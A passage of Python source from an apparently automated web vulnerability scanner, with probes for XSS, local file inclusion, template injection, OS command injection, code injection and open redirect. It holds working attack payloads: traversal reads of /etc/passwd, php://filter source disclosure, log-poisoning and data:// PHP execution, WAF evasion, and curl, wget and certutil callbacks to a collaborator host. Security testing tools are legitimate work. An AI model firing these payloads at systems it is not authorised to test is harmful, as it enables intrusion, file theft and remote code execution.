        and canary-near-DOM-sink reflections inside <script> are flagged as potential DOM XSS."""
        if ip.kind not in self.HEAVY_KINDS + ("header", "cookie"):
            return []
        if not self._xss_response_usable(base):
            return []
        # content-type gate: reflected markup only executes in HTML/XHTML/XML or script bodies —
        # skip JSON/CSS/plain/images/fonts so a raw `<svg` echoed into a non-executable response
        # is never mislabelled as XSS.
        ct = ""
        try:
            ct = (base.headers or {}).get("content-type", "").lower()
        except Exception:
            ct = ""
        if ct and not any(s in ct for s in ("html", "xhtml", "xml", "javascript", "ecmascript")):
            return []

        mark = self._canary()
        findings: list[WebFinding] = []

        # ---- PHASE 1: clean canary -> find reflections + classify contexts ----
        probeA = await self._send_evasive(ip, mark)
        if not self._xss_response_usable(probeA):
            return []
        bodyA = probeA.text or ""
        if mark not in bodyA:
            return []

        contexts = []
        seen_sig = set()
        pos = 0
        while True:
            i = bodyA.find(mark, pos)
            if i < 0:
                break
            pos = i + 1
            cx = _xss_classify(bodyA, i)
            sig = (cx["ctx"], cx.get("quote", ""), bool(cx.get("uri", False)))
            if sig not in seen_sig:
                seen_sig.add(sig)
                contexts.append((i, cx))
            if len(contexts) >= 6:        # bound: distinct contexts are what matter, not every echo
                break

        # ---- DOM-sink reflection: canary lands inside a <script> next to a dangerous sink ----
        for i, cx in contexts:
            if cx["ctx"] == "script":
                near = bodyA[max(0, i - 140):i + 140]
                ms = _XSS_DOM_SINK_RE.search(near)
                if ms:
                    findings.append(WebFinding(
                        "xss", "high", ip.base.url, ip.name,
                        f"input reflected inside a <script> block adjacent to DOM sink "
                        f"{ms.group(0)!r} (canary {mark}) - potential DOM-based XSS; confirm the "
                        f"source-to-sink flow in a browser.",
                        "dom-sink", 0.55, verified=False))
                break

        # ---- PHASE 2: per-context breakout confirmation (exact raw-survival oracle) ----
        confirmed_keys = set()
        for i, cx in contexts:
            ctx = cx["ctx"]
            quote = cx.get("quote", "")
            key = (ctx, quote, bool(cx.get("uri", False)))
            if key in confirmed_keys:
                continue
            survived = []
            for tech, payload, head, mode in _xss_vectors(ctx, quote, cx):
                try:
                    if mode == "after":
                        # append `mark + breakout`; the canary precedes the breakout, so the chars
                        # right after the canary ARE our payload. Scan every reflection and require
                        # the structural head to survive VERBATIM (encoding/escaping -> no match).
                        r = await self._send_evasive(ip, mark + payload)
                        if not self._xss_response_usable(r):
                            continue
                        b = r.text or ""
                        hit = False
                        jp = 0
                        while True:
                            j = b.find(mark, jp)
                            if j < 0:
                                break
                            jp = j + 1
                            seg = b[j + len(mark): j + len(mark) + len(head)]
                            if seg == head:
                                hit = True
                                break
                        if hit:
                            survived.append(tech)
                    elif mode == "replace":
                        # URI/scheme vector: replace the whole value with a javascript: URI and confirm
                        # it reflects raw inside an href/src-style attribute (scheme not encoded).
                        val = payload.replace("\x00M\x00", mark)
                        r = await self.client.send(ip.mutate(val))
                        if not self._xss_response_usable(r):
                            continue
                        b = r.text or ""
                        if mark in b and head.search(b):
                            survived.append(tech)
                except Exception:
                    continue
            if survived:
                confirmed_keys.add(key)
                label = {
                    "text": "HTML text",
                    "attr": (((quote + "-quoted") if quote else "unquoted") + " attribute"
                             + (" (URI/href)" if cx.get("uri") else "")),
                    "script": "<script> " + (("JS " + quote + "-string") if quote else "JS statement"),
                    "comment": "HTML comment",
                    "css": "<style>/CSS",
                }.get(ctx, ctx)
                findings.append(WebFinding(
                    "xss", "high", ip.base.url, ip.name,
                    f"reflected XSS in {label} context (canary {mark}): breakout survived UNENCODED "
                    f"via {', '.join(survived)}. Structural metacharacters reached the response intact "
                    f"(entity/backslash escaping absent at the sink).",
                    f"reflected-{ctx}", 0.95, verified=True))

        # ---- POLYGLOT fallback: only if no context-specific reflected XSS was confirmed ----
        if not any(getattr(f, "verified", False) and f.technique.startswith("reflected")
                   for f in findings):
            try:
                r = await self._send_evasive(ip, mark + _XSS_POLYGLOT)
                if not self._xss_response_usable(r):
                    return findings
                b = r.text or ""
                j = b.find(mark)
                if j >= 0:
                    near = b[j: j + len(mark) + len(_XSS_POLYGLOT) + 24]
                    low = near.lower()
                    has_tag = ("<svg" in low) or ("<img" in low)
                    has_handler = bool(re.search(r"onload=|onerror=|onclick=", near, re.I))
                    escaped = ("&lt;" in near) or ("&#x3c;" in low) or ("&#60;" in near)
                    if has_tag and has_handler and not escaped:
                        findings.append(WebFinding(
                            "xss", "high", ip.base.url, ip.name,
                            f"reflected XSS: multi-context polyglot survived UNENCODED at canary {mark} "
                            f"(executable tag + event handler intact; context boundary-agnostic).",
                            "reflected-polyglot", 0.8, verified=True))
            except Exception:
                pass

        return findings

    def _xss_context(body: str, i: int) -> str:
        pre = body[max(0, i - 120):i].lower()
        if pre.rfind("<script") > pre.rfind("</script"):
            return "javascript"
        if "<!--" in pre and "-->" not in pre:
            return "html-comment"
        if (pre.count('"') % 2 == 1) or (pre.count("'") % 2 == 1):
            return "attribute"
        return "html-text"

    # -- LFI / path traversal ------------------------------------------------
    async def _lfi(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        """Local File Inclusion / path traversal — maximally comprehensive. Every technique family
        below sends REAL probes and confirms with an EVIDENCE oracle (a file-content signature, a
        base64-decoded secret, an executed command's output, a computed value, or an OAST callback),
        never by reflection. Every oracle is gated 'NEW vs base' so a page that already shows the
        signature (a tutorial / CTF hint) cannot produce a false positive. WAF-blocked probes are
        retried with encoded mutations via the same path _send_evasive uses."""
        if ip.kind not in self.HEAVY_KINDS:
            return []
        btext = base.text or ""
        passwd_in_base = bool(_LFI_PASSWD_RE.search(btext))
        try:
            from agenticscanner.scanners.payload_mutations import mutations_with_names as _mut
        except Exception:
            _mut = None

        async def _fetch(value: str, pre_encoded: bool = False, append: bool = False,
                         extra_headers: dict = None):
            """Send `value` at this insertion point; retry WAF-blocked probes with encoded variants.
            pre_encoded values are spliced RAW into the query so %2527/%c0%af survive unchanged."""
            if pre_encoded and ip.kind == "query":
                req = self._raw_query_req(ip, value)
            else:
                req = ip.mutate(value, mode="append" if append else "replace")
            if extra_headers:
                req.headers = {**(req.headers or {}), **extra_headers}
            r = await self.client.send(req)
            if self._blocked(r) and _mut is not None:
                for _n, mvar in _mut(value):
                    req2 = self._raw_query_req(ip, mvar) if ip.kind == "query" \
                        else ip.mutate(mvar, mode="replace")
                    if extra_headers:
                        req2.headers = {**(req2.headers or {}), **extra_headers}
                    r2 = await self.client.send(req2)
                    if not self._blocked(r2):
                        logger.info(f"[web_audit] LFI WAF-evasion '{_n}' bypassed block on "
                                    f"{ip.name!r} @ {ip.base.url}")
                        return r2
            return r

        async def _sweep(seps, build, oracle, in_base):
            """Run the depth×encoding traversal matrix for one target/oracle; return (label,val,resp)
            on the first NEW signature, else None."""
            if in_base:
                return None
            for depth in _LFI_DEPTHS:
                for label, up, slash, pre in seps:
                    if pre and ip.kind != "query":
                        continue            # pre-encoded only survives a raw query splice
                    val = build(up, slash, depth)
                    r = await _fetch(val, pre_encoded=pre)
                    if r.status and oracle.search(r.text or "") and not oracle.search(btext):
                        return (label, val, r)
            return None

        # 1) php://filter base64 — SOURCE DISCLOSURE + /etc/passwd (decode & verify)
        for res in ("/etc/passwd", "../../../../../../../../etc/passwd"):
            for tmpl in (f"php://filter/convert.base64-encode/resource={res}",
                         f"php://filter/read=convert.base64-encode/resource={res}"):
                r = await _fetch(tmpl)
                if r.status:
                    dec = _lfi_b64_find(r.text or "", _LFI_PASSWD_RE)
                    if dec and not passwd_in_base:
                        return [WebFinding("lfi", "high", ip.base.url, ip.name,
                                f"php://filter base64 disclosed /etc/passwd (decoded: "
                                f"{dec.strip().splitlines()[0][:80]!r}) — file read confirmed.",
                                "php-filter-base64", 0.95, verified=True)]
        if not _LFI_PHP_SRC_RE.search(btext):
            cands = []
            if ip.original and "/" not in str(ip.original) and "\\" not in str(ip.original):
                cands += [str(ip.original), f"{ip.original}.php"]
            cands += _lfi_source_candidates(ip.base.url)
            seen = set()
            for cand in cands:
                if cand in seen:
                    continue
                seen.add(cand)
                r = await _fetch(f"php://filter/convert.base64-encode/resource={cand}")
                if r.status:
                    dec = _lfi_b64_find(r.text or "", _LFI_PHP_SRC_RE)
                    if dec:
                        return [WebFinding("lfi", "high", ip.base.url, ip.name,
                                f"php://filter base64 disclosed server-side source of {cand!r} "
                                f"(decoded PHP tags present) — source-code disclosure.",
                                "php-filter-source", 0.9, verified=True)]

        # 2) traversal → /etc/passwd (depths × url/double-url/overlong/nested/null-byte)
        hit = await _sweep(_LFI_NIX_SEPS,
                           lambda up, slash, d: (up * d) + "etc" + slash + "passwd",
                           _LFI_PASSWD_RE, passwd_in_base)
        if hit:
            label, val, r = hit
            return [WebFinding("lfi", "high", ip.base.url, ip.name,
                    f"path traversal ({label}) returned /etc/passwd for {val!r} — LFI confirmed.",
                    "file-read", 0.95, verified=True)]
        if not passwd_in_base:
            for val in ("/etc/passwd", "file:///etc/passwd", "/etc/passwd%00"):
                r = await _fetch(val, pre_encoded=("%00" in val) and ip.kind == "query")
                if r.status and _LFI_PASSWD_RE.search(r.text or ""):
                    return [WebFinding("lfi", "high", ip.base.url, ip.name,
                            f"absolute file read {val!r} returned /etc/passwd — LFI confirmed.",
                            "file-read", 0.95, verified=True)]
        if not passwd_in_base and ip.kind == "query":
            for up, slash in (("..%2f", "%2f"), ("../", "/")):
                core = up * 8 + "etc" + slash + "passwd"
                for suf in ("%00", "%00.php", "%00.html"):
                    r = await _fetch(core + suf, pre_encoded=True)
                    if r.status and _LFI_PASSWD_RE.search(r.text or ""):
                        return [WebFinding("lfi", "high", ip.base.url, ip.name,
                                f"null-byte truncation {core + suf!r} returned /etc/passwd — LFI confirmed.",
                                "null-byte", 0.9, verified=True)]

        # 3) Windows targets (win.ini / boot.ini)
        winini_in_base = bool(_LFI_WIN_INI_RE.search(btext))
        hit = await _sweep(_LFI_WIN_SEPS,
                           lambda up, slash, d: (up * d) + "windows" + slash + "win.ini",
                           _LFI_WIN_INI_RE, winini_in_base)
        if hit:
            label, val, r = hit
            return [WebFinding("lfi", "high", ip.base.url, ip.name,
                    f"path traversal ({label}) returned Windows win.ini for {val!r} — LFI confirmed.",
                    "file-read", 0.95, verified=True)]
        bootini_in_base = bool(_LFI_BOOT_INI_RE.search(btext))
        hit = await _sweep(_LFI_WIN_SEPS,
                           lambda up, slash, d: (up * d) + "boot.ini",
                           _LFI_BOOT_INI_RE, bootini_in_base)
        if hit:
            label, val, r = hit
            return [WebFinding("lfi", "high", ip.base.url, ip.name,
                    f"path traversal ({label}) returned Windows boot.ini for {val!r} — LFI confirmed.",
                    "file-read", 0.9, verified=True)]
        if not winini_in_base:
            for val in (r"C:\windows\win.ini", "C:/windows/win.ini", "file:///C:/windows/win.ini"):
                r = await _fetch(val)
                if r.status and _LFI_WIN_INI_RE.search(r.text or ""):
                    return [WebFinding("lfi", "high", ip.base.url, ip.name,
                            f"absolute Windows file read {val!r} returned win.ini — LFI confirmed.",
                            "file-read", 0.95, verified=True)]

        # 4) /proc/self/environ (canary-poisoned) + /proc/self/cmdline
        if not _LFI_ENVIRON_RE.search(btext):
            ua_canary = "lfienv" + self._canary()
            for up, slash, pre in (("..%2f", "%2f", True), ("../", "/", False)):
                if pre and ip.kind != "query":
                    continue
                val = up * 8 + "proc" + slash + "self" + slash + "environ"
                r = await _fetch(val, pre_encoded=pre,
                                 extra_headers={"User-Agent": ua_canary, "Referer": ua_canary})
                body = r.text or ""
                if r.status and _LFI_ENVIRON_RE.search(body):
                    verified = ua_canary in body and ua_canary not in btext
                    extra = (" with our injected User-Agent canary reflected (env poisoning → RCE)"
                             if verified else "")
                    return [WebFinding("lfi", "high", ip.base.url, ip.name,
                            f"/proc/self/environ disclosed via {val!r}{extra} — LFI confirmed.",
                            "proc-environ", 0.95 if verified else 0.85, verified=True)]
        if not _LFI_CMDLINE_RE.search(btext):
            for up, slash, pre in (("..%2f", "%2f", True), ("../", "/", False)):
                if pre and ip.kind != "query":
                    continue
                val = up * 8 + "proc" + slash + "self" + slash + "cmdline"
                r = await _fetch(val, pre_encoded=pre)
                if r.status and _LFI_CMDLINE_RE.search(r.text or ""):
                    return [WebFinding("lfi", "high", ip.base.url, ip.name,
                            f"/proc/self/cmdline disclosed the web process argv via {val!r} — LFI confirmed.",
                            "proc-cmdline", 0.85, verified=True)]

        # 5) expect:// RCE — runs `id`; uid=NN(name) gid= cannot come from reflection
        if not _LFI_EXPECT_RE.search(btext):
            for val in ("expect://id", "expect://id;id"):
                r = await _fetch(val)
                if r.status and _LFI_EXPECT_RE.search(r.text or ""):
                    ev = _LFI_EXPECT_RE.search(r.text or "").group(0)[:80]
                    return [WebFinding("rce", "critical", ip.base.url, ip.name,
                            f"expect:// wrapper executed `id` -> {ev} — LFI-to-RCE confirmed.",
                            "expect-wrapper", 0.95, verified=True)]

        # 6) data:// & php://input RCE — a computed product the payload never contains
        if _LFI_RCE_PROD not in btext:
            b64_php = _b64.b64encode(_LFI_RCE_PHP.encode()).decode()
            for val, tech in ((f"data://text/plain,{_LFI_RCE_PHP}", "data-wrapper"),
                              (f"data://text/plain;base64,{b64_php}", "data-wrapper-b64"),
                              (f"data:text/plain;base64,{b64_php}", "data-wrapper-b64")):
                r = await _fetch(val)
                if r.status and _LFI_RCE_PROD in (r.text or ""):
                    return [WebFinding("rce", "critical", ip.base.url, ip.name,
                            f"{tech} executed PHP (computed {_LFI_RCE_A}*{_LFI_RCE_B}={_LFI_RCE_PROD}) "
                            f"— LFI-to-RCE confirmed (allow_url_include).",
                            tech, 0.95, verified=True)]
            try:
                mreq = ip.mutate("php://input")
                preq = Request(method="POST", url=mreq.url,
                               headers={**(mreq.headers or {}),
                                        "Content-Type": "application/x-www-form-urlencoded"},
                               body=_LFI_RCE_PHP, content_type="")
                r = await self.client.send(preq)
                if r.status and _LFI_RCE_PROD in (r.text or ""):
                    return [WebFinding("rce", "critical", ip.base.url, ip.name,
                            f"php://input executed PHP from the POST body (computed {_LFI_RCE_PROD}) "
                            f"— LFI-to-RCE confirmed.", "php-input", 0.95, verified=True)]
            except Exception:
                pass

        # 7) zip:// / phar:// wrappers — best-effort, confirmed only by a real file/source sig
        for val in ("zip://../../../../var/www/html/uploads/archive.zip%23shell.php",
                    "phar://../../../../tmp/test.phar/test.txt"):
            r = await _fetch(val)
            if r.status and _LFI_PASSWD_RE.search(r.text or "") and not passwd_in_base:
                return [WebFinding("lfi", "high", ip.base.url, ip.name,
                        f"archive wrapper {val!r} disclosed file contents — LFI confirmed.",
                        "zip-phar-wrapper", 0.8, verified=True)]

        # 8) log file disclosure, then log-poisoning RCE
        if not _LFI_ACCESSLOG_RE.search(btext):
            readable_log = None
            for lp in _LFI_LOG_PATHS:
                for up, slash, pre in (("..%2f", "%2f", True), ("../", "/", False)):
                    if pre and ip.kind != "query":
                        continue
                    val = up * 8 + lp.replace("/", slash)
                    r = await _fetch(val, pre_encoded=pre)
                    if r.status and _LFI_ACCESSLOG_RE.search(r.text or ""):
                        readable_log = (lp, up, slash, pre)
                        break
                if readable_log:
                    break
            if readable_log:
                lp, up, slash, pre = readable_log
                log_val = up * 8 + lp.replace("/", slash)
                if "access" in lp and _LFI_RCE_PROD not in btext:
                    try:
                        await self.client.send(Request(method="GET", url=ip.base.url,
                                                       headers={**(ip.base.headers or {}),
                                                                "User-Agent": _LFI_RCE_PHP}))
                        r = await _fetch(log_val, pre_encoded=pre)
                        if r.status and _LFI_RCE_PROD in (r.text or ""):
                            return [WebFinding("rce", "critical", ip.base.url, ip.name,
                                    f"log-poisoning RCE: a PHP User-Agent was logged to {lp} and executed "
                                    f"when included (computed {_LFI_RCE_PROD}) — LFI-to-RCE confirmed.",
                                    "log-poisoning", 0.95, verified=True)]
                    except Exception:
                        pass
                return [WebFinding("lfi", "high", ip.base.url, ip.name,
                        f"server log file {lp} disclosed via {log_val!r} (access-log lines returned) "
                        f"— LFI confirmed (log-poisoning to RCE possible).", "log-read", 0.9, verified=True)]

        # 9) blind, OAST-confirmed wrappers (RCE-capable) — only when a collaborator is wired
        if self.oob and hasattr(self.oob, "new_payload"):
            try:
                token, cb = self.oob.new_payload()
                host = cb.split("//", 1)[-1].rstrip("/")
                for val in (f"expect://curl -s {cb}",
                            f"data://text/plain,<?php system('curl -s {cb}');?>",
                            f"http://{host}/lfi-rfi.txt"):
                    await self.client.send(ip.mutate(val))
                self._oast_pending.append((token, WebFinding(
                    "lfi", "high", ip.base.url, ip.name,
                    f"blind LFI/RFI: an out-of-band callback is expected on token {token} "
                    f"(expect://curl / data:// system() / remote include).", "oast", 0.9, verified=True)))
            except Exception:
                pass
        return []

    # -- SSTI (deep, multi-engine: computed-math detection + per-engine RCE + blind OOB) ------
    async def _ssti_send(self, ip: "InsertionPoint", payload: str):
        """Send `original + payload` with automatic WAF-evasion retry (so an engine behind a filter
        that blocks `{{`/`${` still gets the url-decoded sigil). Falls back to a plain append mutate
        if the evasion helper is unavailable."""
        try:
            return await self._send_evasive(ip, payload)
        except Exception:
            return await self.client.send(ip.mutate(ip.original + payload, mode="append"))

    async def _ssti(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        """Server-side template injection across every major engine family.

        Phase 1 — multi-engine detection by COMPUTED math: each engine's own arithmetic syntax is
        sent with random 4-digit factors; a hit requires the PRODUCT (which the literal payload can
        never contain) to appear, the literal template to be ABSENT (not merely reflected), the
        product to be ABSENT from the baseline page, and a SECOND distinct expression (different
        factors) to reproduce it. Single-expression hits are reported verified=False.

        Phase 2 — per-engine RCE: for every family whose math evaluated, fire output-capturing RCE
        gadgets running `id` (oracle: uid=NN(...), impossible to reflect) and `echo $((A+B))` (oracle:
        the SUM, which the literal — carrying only A and B — can never contain). Confirmed => critical.

        Phase 3 — blind SSTI via OOB: when a Collaborator-like adapter is wired, engine-driven curl
        callbacks catch template injection on endpoints that render nothing back."""
        if ip.kind not in self.HEAVY_KINDS:
            return []
        if self._is_auth_point(ip):
            return []                      # don't fuzz template payloads into credential fields
        base_text = base.text or ""
        seed = f"{ip.base.url}|{ip.name}|{self._canary()}"
        findings: list[WebFinding] = []
        confirmed_families: list[str] = []

        # ---- Phase 1: multi-engine computed-math detection ----
        for family, tmpl in _SSTI_MATH:
            a, b = _ssti_nonce(seed + tmpl + "m")
            prod = str(a * b)
            if prod in base_text:          # product already on the page → oracle unusable, skip
                continue
            payload = tmpl.replace("AAA", str(a)).replace("BBB", str(b))
            r = await self._ssti_send(ip, payload)
            rt = r.text or ""
            if not r.status or prod not in rt:
                continue
            # reflection guards: neither the whole template nor the raw `a*b` arithmetic may be what
            # we matched — only an EVALUATED product counts.
            if payload in rt or f"{a}*{b}" in rt or f"{a} * {b}" in rt:
                continue
            # cross-verify with a DISTINCT expression (different random factors, same engine syntax)
            c, d = _ssti_nonce(seed + tmpl + "v")
            vprod = str(c * d)
            xverified = False
            if vprod not in base_text:
                vpayload = tmpl.replace("AAA", str(c)).replace("BBB", str(d))
                rv = await self._ssti_send(ip, vpayload)
                rvt = rv.text or ""
                if (rv.status and vprod in rvt and vpayload not in rvt
                        and f"{c}*{d}" not in rvt and f"{c} * {d}" not in rvt):
                    xverified = True
            confirmed_families.append(family)
            ev = (f"template injection ({family}): {payload!r} evaluated to {prod}"
                  + (f"; cross-verified by a 2nd expression -> {vprod}." if xverified
                     else " (single expression; cross-verify did not reproduce — needs review)."))
            fnd = WebFinding("ssti", "high", ip.base.url, ip.name, ev,
                             f"math-eval/{family.split('/')[0]}",
                             0.92 if xverified else 0.6, verified=xverified)
            if xverified:
                findings.insert(0, fnd)    # keep a verified hit at the front
            else:
                findings.append(fnd)

        if not confirmed_families:
            return []                      # no engine evaluated anything → never fling RCE gadgets

        # ---- Phase 2: per-engine RCE (output-capturing gadgets, reflection-proof oracles) ----
        ra, rb = _ssti_nonce(seed + "rce")
        rsum = ra + rb
        sum_re = re.compile(rf"(?<!\d){rsum}(?!\d)")
        cmds = [("id", _SSTI_ID_RE)]
        if str(rsum) not in base_text:
            cmds.append((f"echo $(({ra}+{rb}))", sum_re))
        for fam, gtmpl in _SSTI_RCE:
            for cmd, rx in cmds:
                gad = gtmpl.replace("CMDCMD", cmd)
                r = await self._ssti_send(ip, gad)
                rt = r.text or ""
                if not r.status or gad in rt:   # whole gadget reflected verbatim => not execution
                    continue
                m = rx.search(rt)
                if not m:
                    continue
                how = "ran `id`" if cmd == "id" else f"ran {cmd!r} (arithmetic executed in a shell)"
                rce = WebFinding("rce", "critical", ip.base.url, ip.name,
                                 f"SSTI -> remote code execution ({fam}): gadget {how}; "
                                 f"output {m.group(0)[:80]!r} returned — reflection-proof oracle.",
                                 f"ssti-rce/{fam}", 0.97, verified=True)
                return [rce] + findings

        # ---- Phase 3: blind SSTI via out-of-band callback ----
        if self.oob and hasattr(self.oob, "new_payload"):
            try:
                token, cb = self.oob.new_payload()
                for gtmpl in _SSTI_OOB:
                    await self._ssti_send(ip, gtmpl.replace("CBURL", cb))
                self._oast_pending.append((token, WebFinding(
                    "ssti", "critical", ip.base.url, ip.name,
                    f"blind SSTI: engine-driven out-of-band callback expected on token {token}.",
                    "ssti-oob", 0.9, verified=True)))
            except Exception:
                pass
        return findings

    # -- command injection (OS shell: in-band id + reflection-proof echo marker + time-blind + OOB) --
    async def _cmdi(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        """Maximally comprehensive OS command injection. Four technique layers, each with a real
        confirmation oracle (not reflection):

          1. in-band `id`      — unix `uid=NN(name) gid=NN(` output across every separator/wrapper;
                                 produced only by execution, absent from the base page.
          2. echo marker       — a glued canary emitted by `echo`; unix probes use a NESTED `$(echo …)`
                                 so the glued token is reflection-proof BY CONSTRUCTION, windows plain-echo
                                 probes are confirmed by the strip oracle (_cmdi_executed).
          3. time-based blind  — control(0s) vs slow(5s) differential per family, re-confirmed 2x to beat
                                 jitter (sleep / ping -c / ping -n for busybox & windows).
          4. blind OOB         — curl/wget/nslookup/certutil to the collaborator, correlated later.

        WAF-blocked in-band probes are retried with encodings via _send_evasive."""
        if ip.kind not in self.HEAVY_KINDS:
            return []
        base_text = base.text or ""
        orig = str(ip.original)

        # ---- layer 1: in-band `id` execution (strongest, OS-independent of reflection) ----------
        base_id = bool(_CMDI_ID_RE.search(base_text))
        if not base_id:
            for pay in _CMDI_ID_PAYLOADS:
                r = await self._send_evasive(ip, pay)
                if not r or not r.status or self._blocked(r):
                    continue
                m = _CMDI_ID_RE.search(r.text or "")
                if m:
                    return [WebFinding("rce", "critical", ip.base.url, ip.name,
                            f"OS command injection (in-band): payload {pay!r} executed `id` -> "
                            f"{m.group(0)[:80]}", "in-band-id", 0.97, verified=True)]

        # ---- layer 2: reflection-proof `echo` marker (unix $()/backtick + windows plain) --------
        pre, mid, suf = self._canary(), self._canary(), self._canary()
        glued = pre + mid + suf
        if glued not in base_text:
            for suffix, tech, refl_proof in _cmdi_marker_payloads(pre, mid, suf):
                r = await self._send_evasive(ip, suffix)
                if not r or not r.status or self._blocked(r):
                    continue
                text = r.text or ""
                if refl_proof:
                    # the glued token is NEVER contiguous in the literal payload -> contiguity == execution
                    if glued in text and glued not in base_text:
                        return [WebFinding("rce", "critical", ip.base.url, ip.name,
                                f"OS command injection (in-band): {tech} payload made the shell echo the "
                                f"marker {glued!r} (reflection-proof — the literal payload never contains "
                                f"the contiguous marker).", f"in-band-echo:{tech}", 0.95, verified=True)]
                else:
                    sent = orig + suffix
                    forms = [sent, suffix,
                             _htmlmod.escape(sent), _htmlmod.escape(suffix),
                             _url.quote(sent, safe=""), _url.quote(suffix, safe="")]
                    if _cmdi_executed(text, forms, glued):
                        return [WebFinding("rce", "critical", ip.base.url, ip.name,
                                f"OS command injection (in-band, windows): {tech} payload made cmd.exe echo "
                                f"the marker {glued!r} (survives after stripping every echoed form of the "
                                f"payload).", f"in-band-echo:{tech}", 0.9, verified=True)]

        # ---- layer 3: time-based blind (statistical control differential, re-confirmed) ---------
        if self.time_checks and base.elapsed_ms < 3000:
            for ctrl_p, slow_p, label in _CMDI_TIME_PAIRS:
                c1 = await self.client.send(ip.mutate(orig + ctrl_p))
                s1 = await self.client.send(ip.mutate(orig + slow_p))
                if not (c1.status and s1.status) or self._blocked(c1) or self._blocked(s1):
                    continue
                d1 = s1.elapsed_ms - c1.elapsed_ms
                if d1 < _CMDI_TIME_THRESH_MS:
                    continue
                # re-confirm with an independent control+slow pair so a one-off latency spike can't pass
                c2 = await self.client.send(ip.mutate(orig + ctrl_p))
                s2 = await self.client.send(ip.mutate(orig + slow_p))
                if not (c2.status and s2.status):
                    continue
                d2 = s2.elapsed_ms - c2.elapsed_ms
                if d2 >= _CMDI_TIME_THRESH_MS:
                    return [WebFinding("rce", "critical", ip.base.url, ip.name,
                            f"OS command injection (time-based blind, {label}): {slow_p!r} delayed "
                            f"{d1:.0f}ms / {d2:.0f}ms over the control (confirmed 2x).",
                            "time-based", 0.9, verified=True)]

        # ---- layer 4: blind out-of-band (curl/wget/nslookup/certutil to collaborator) ----------
        if self.oob and hasattr(self.oob, "new_payload"):
            try:
                token, cb = self.oob.new_payload()
                host = cb.split("//", 1)[-1].rstrip("/").split("/")[0]
                for v in (orig + f";curl {cb}", orig + f";wget -qO- {cb}", orig + f";nslookup {host}",
                          orig + f"$(curl {cb})", orig + f"`curl {cb}`", orig + f"|curl {cb}",
                          orig + f"& nslookup {host} &",
                          orig + f"& certutil -urlcache -f http://{host}/a a &"):
                    await self.client.send(ip.mutate(v))
                self._oast_pending.append((token, WebFinding(
                    "rce", "critical", ip.base.url, ip.name,
                    f"blind OS command injection: out-of-band callback expected on token {token} "
                    f"(curl/wget/nslookup/certutil to the collaborator host).", "oast", 0.9, verified=True)))
            except Exception:
                pass
        return []

    async def _code_injection(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        """PHP/Ruby/Perl/Python eval-sink injection — time-based blind. control(0s) vs slow(9s)
        differential isolates the injected sleep from network jitter; confirmed twice. Distinct from
        _cmdi (OS shell) and the SQL time-based check."""
        if not self.time_checks or ip.kind not in self.HEAVY_KINDS or base.elapsed_ms >= 3000:
            return []
        for ctrl_p, slow_p, lang in _CODE_SLEEP:
            c = await self.client.send(ip.mutate(ip.original + ctrl_p))
            s = await self.client.send(ip.mutate(ip.original + slow_p))
            if c.status and s.status and (s.elapsed_ms - c.elapsed_ms) >= 6000:
                c2 = await self.client.send(ip.mutate(ip.original + ctrl_p))
                s2 = await self.client.send(ip.mutate(ip.original + slow_p))
                if c2.status and s2.status and (s2.elapsed_ms - c2.elapsed_ms) >= 6000:
                    return [WebFinding("code_injection", "critical", ip.base.url, ip.name,
                            f"server-side code injection (time-based, {lang}): {slow_p!r} delayed "
                            f"{s.elapsed_ms - c.elapsed_ms:.0f}ms vs control (confirmed 2x).",
                            "time-based", 0.85, verified=True)]
        return []

    # -- open redirect -------------------------------------------------------
    async def _open_redirect(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        """Open redirect — many scheme / slash / encoding / whitelist-bypass vectors, each CONFIRMED by
        RESOLVING the response Location (or a client-side redirect target) and requiring its HOST to be
        the attacker host. Host-based confirmation is reflection-proof: a same-origin Location that
        merely echoes our payload inside a query parameter has host != attacker, so it cannot
        false-positive (the old substring check `mark in loc` did)."""
        if ip.kind not in ("query", "body"):
            return []
        looks_urlish = (str(ip.original).startswith(("http", "//", "/", "\\"))
                        or ip.name.lower() in _REDIRECT_PARAMS)
        if not looks_urlish:
            return []
        host = f"or{self._canary()}.example.com"            # unique attacker host (never natural)
        th = _url.urlsplit(ip.base.url).hostname or "target.example"
        vectors = [
            f"https://{host}/",                 # absolute
            f"//{host}/",                       # scheme-relative
            f"https:/{host}",                   # missing-slash (browsers normalise)
            f"https:{host}",                    # scheme-colon
            f"/\\{host}/",                      # backslash -> //
            f"\\/\\/{host}/",                   # mixed slashes
            f"////{host}/",                     # extra slashes
            f"https://{th}@{host}/",            # userinfo-confusion (real host is the attacker)
            f"https://{host}%23{th}/",          # encoded-fragment (#target ignored, host=attacker)
            f"https://{host}%2f{th}/",          # path confusion
            f"/%2f%2f{host}/",                  # encoded scheme-relative
            f"/%5c%5c{host}/",                  # encoded backslashes
            f"https:%2f%2f{host}/",             # encoded slashes after scheme
            f"http://{host}/",                  # plain http
        ]
        client_re = re.compile(
            rf'(?:\burl\s*=|location\.(?:href|replace\s*\()|window\.location\s*=|'
            rf'<meta[^>]+http-equiv=["\']?refresh[^>]+url=)\s*["\']?\s*(?:https?:)?(?:\\?/){{2}}'
            rf'{re.escape(host)}', re.I)
        for payload in vectors:
            r = await self.client.send(ip.mutate(payload))
            if self._blocked(r):
                continue
            loc = (r.headers or {}).get("location", "") or (r.headers or {}).get("Location", "")
            if loc:
                dest = _url.urljoin(ip.base.url, loc.replace("\\", "/"))
                if (_url.urlsplit(dest).hostname or "").lower() == host:
                    return [WebFinding("open_redirect", "medium", ip.base.url, ip.name,
                            f"open redirect: payload {payload!r} -> Location resolves OFF-SITE to {host} "
                            f"(Location: {loc[:90]}).", "location-header", 0.9, verified=True)]
            if client_re.search(r.text or ""):
                return [WebFinding("open_redirect", "medium", ip.base.url, ip.name,
                        f"open redirect (client-side): payload {payload!r} drives a JS/meta redirect to "
                        f"{host}.", "client-redirect", 0.75, verified=True)]
        return []

    # -- CRLF / HTTP response header injection & response splitting -----------
    async def _crlf(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        """CRLF / HTTP response-header injection & response splitting. Fires MANY CR/LF encodings
        (raw, %0d%0a, %0a, %0D%0A, double-url %250d%250a, overlong-UTF8, %u000d%u000a) that inject a
        UNIQUE canary header or Set-Cookie, and confirms ONLY when the canary lands in the RESPONSE
        HEADER block (never the body — reflection-proof). The canary name/value make a natural header
        collision impossible, so this cannot false-positive on a pre-existing header."""
